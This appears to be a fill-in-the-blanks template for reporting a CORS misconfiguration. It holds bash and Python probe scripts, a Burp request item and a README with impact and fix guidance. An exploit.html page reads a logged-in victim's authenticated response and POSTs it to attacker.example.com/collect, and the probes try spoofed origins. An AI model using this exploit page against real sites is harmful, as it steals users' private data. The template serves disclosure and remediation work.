---
type: cors
---

# CORS PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
ATTACKER_ORIGIN="https://attacker.example.com"

echo "=== Step 1: Baseline (no Origin) ==="
curl -sSi -o /tmp/cors_base.head "${TARGET}{ENDPOINT}" \
  -H "Cookie: session={YOUR_SESSION_COOKIE}" \
  | grep -iE '^(access-control-|content-type:|set-cookie:)' || true
echo ""

echo "=== Step 2: Probe with attacker Origin ==="
curl -sSi -o /tmp/cors_attacker.head "${TARGET}{ENDPOINT}" \
  -H "Origin: ${ATTACKER_ORIGIN}" \
  -H "Cookie: session={YOUR_SESSION_COOKIE}" \
  | tee /tmp/cors_attacker_full.txt \
  | grep -iE '^(access-control-)' || true
echo ""

echo "=== Step 3: Verify ACAO reflects attacker Origin AND credentials=true ==="
ACAO=$(grep -i '^access-control-allow-origin:' /tmp/cors_attacker.head | head -1 | tr -d '\r')
ACAC=$(grep -i '^access-control-allow-credentials:' /tmp/cors_attacker.head | head -1 | tr -d '\r')
echo "ACAO: $ACAO"
echo "ACAC: $ACAC"

if echo "$ACAO" | grep -iq "$ATTACKER_ORIGIN" && echo "$ACAC" | grep -iq "true"; then
  echo "[VULNERABLE] ACAO reflects attacker origin with credentials=true"
else
  echo "[NOT_VULNERABLE] ACAO/ACAC do not satisfy exfil preconditions"
  exit 1
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

CORS misconfiguration on {ENDPOINT}. The endpoint reflects an arbitrary
Origin into Access-Control-Allow-Origin while also returning
Access-Control-Allow-Credentials: true, which lets a malicious page
exfiltrate authenticated responses cross-origin.
"""
import sys

import requests

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"
ATTACKER_ORIGINS = [
    "https://attacker.example.com",
    "https://x.attacker.example.com",
    "null",
    "https://{TARGET_HOST}.attacker.example.com",  # subdomain regex weakness
]
SESSION_COOKIE = "{YOUR_SESSION_COOKIE}"


def probe(origin: str) -> tuple[str, str, str]:
    headers = {"Origin": origin}
    cookies = {"session": SESSION_COOKIE} if SESSION_COOKIE != "{YOUR_SESSION_COOKIE}" else {}
    r = requests.get(f"{TARGET}{ENDPOINT}", headers=headers, cookies=cookies, timeout=10)
    return (
        r.headers.get("Access-Control-Allow-Origin", ""),
        r.headers.get("Access-Control-Allow-Credentials", ""),
        r.text[:200],
    )


def main() -> int:
    vuln = []
    for origin in ATTACKER_ORIGINS:
        acao, acac, body = probe(origin)
        reflected = acao.lower() == origin.lower() or acao == "*"
        with_creds = acac.lower() == "true"
        marker = "VULN" if reflected and with_creds and acao != "*" else "ok"
        if acao == "*" and with_creds:
            marker = "ok"  # browsers reject this combination
        print(f"[{marker}] Origin={origin!r}  ACAO={acao!r}  ACAC={acac!r}")
        if marker == "VULN":
            vuln.append(origin)

    if vuln:
        print(f"\n[VULNERABLE] {len(vuln)} attacker origin(s) reflected with credentials=true")
        print("Open exploit.html (next section) in a browser logged in to {TARGET_HOST}")
        return 0
    print("\n[NOT_VULNERABLE] CORS does not allow cross-origin exfil under tested conditions")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

### exploit.html (host on attacker.example.com)

```html
<!doctype html>
<meta charset="utf-8">
<title>CORS PoC</title>
<script>
fetch("https://{TARGET_HOST}{ENDPOINT}", { credentials: "include" })
  .then(r => r.text())
  .then(t => {
    document.body.textContent = t;
    // Exfiltrate (in a real attack, sent to attacker collector)
    return fetch("https://attacker.example.com/collect", {
      method: "POST", body: t,
    });
  })
  .catch(e => document.body.textContent = "blocked: " + e);
</script>
```

## README.md

```markdown
# {TITLE}

**Type**: CORS Misconfiguration (cross-origin data exfiltration)
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The endpoint at `{ENDPOINT}` reflects the request's `Origin` header into
`Access-Control-Allow-Origin` while also setting
`Access-Control-Allow-Credentials: true`. A victim who is logged in to
`{TARGET_HOST}` and visits an attacker-controlled page can have their
authenticated response read cross-origin.

## Reproduction

### Prerequisites

- A test account on `{TARGET_HOST}` with a valid session cookie
- A web server (or `python3 -m http.server`) reachable as
  `https://attacker.example.com` (any host the browser will treat as
  cross-origin to `{TARGET_HOST}`)

### Steps

1. Replace `{YOUR_SESSION_COOKIE}` in `poc.py` and `poc.sh` with a fresh
   session cookie for `{TARGET_HOST}`.
2. Run `python3 poc.py` to confirm the server-side reflection.
3. Host `exploit.html` and visit it in a browser already logged in to
   `{TARGET_HOST}`; the page renders the authenticated response body.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- Cross-origin exfiltration of any data returned by `{ENDPOINT}` —
  typically session-bound API responses, PII, or tokens.
- Combined with a phishing link, leads to silent account takeover when
  the API exposes password reset tokens, MFA secrets, or API keys.
- Subdomain regex weaknesses (`*.example.com` matching
  `attacker-example.com`) extend the attack surface to any registrable
  attacker domain.

## Suggested Fix

1. Replace dynamic Origin reflection with a **static allowlist** of
   trusted origins; use exact string equality.
2. If multiple subdomains must be allowed, anchor the regex with `\.` and
   `$`: `^https://[a-z0-9-]+\.example\.com$`.
3. Never combine `Access-Control-Allow-Origin: *` with credentials —
   browsers will reject it, but defense in depth matters.
4. Reject `Origin: null` outright; do not include it in the allowlist.
5. Move highly sensitive endpoints (e.g. password reset confirmation)
   off CORS-eligible paths or require an additional CSRF token.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>GET</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[GET {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Origin: https://attacker.example.com
Cookie: session={YOUR_SESSION_COOKIE}

]]></request>
    <comment>CORS — expect ACAO: https://attacker.example.com + ACAC: true</comment>
  </item>
</items>
```
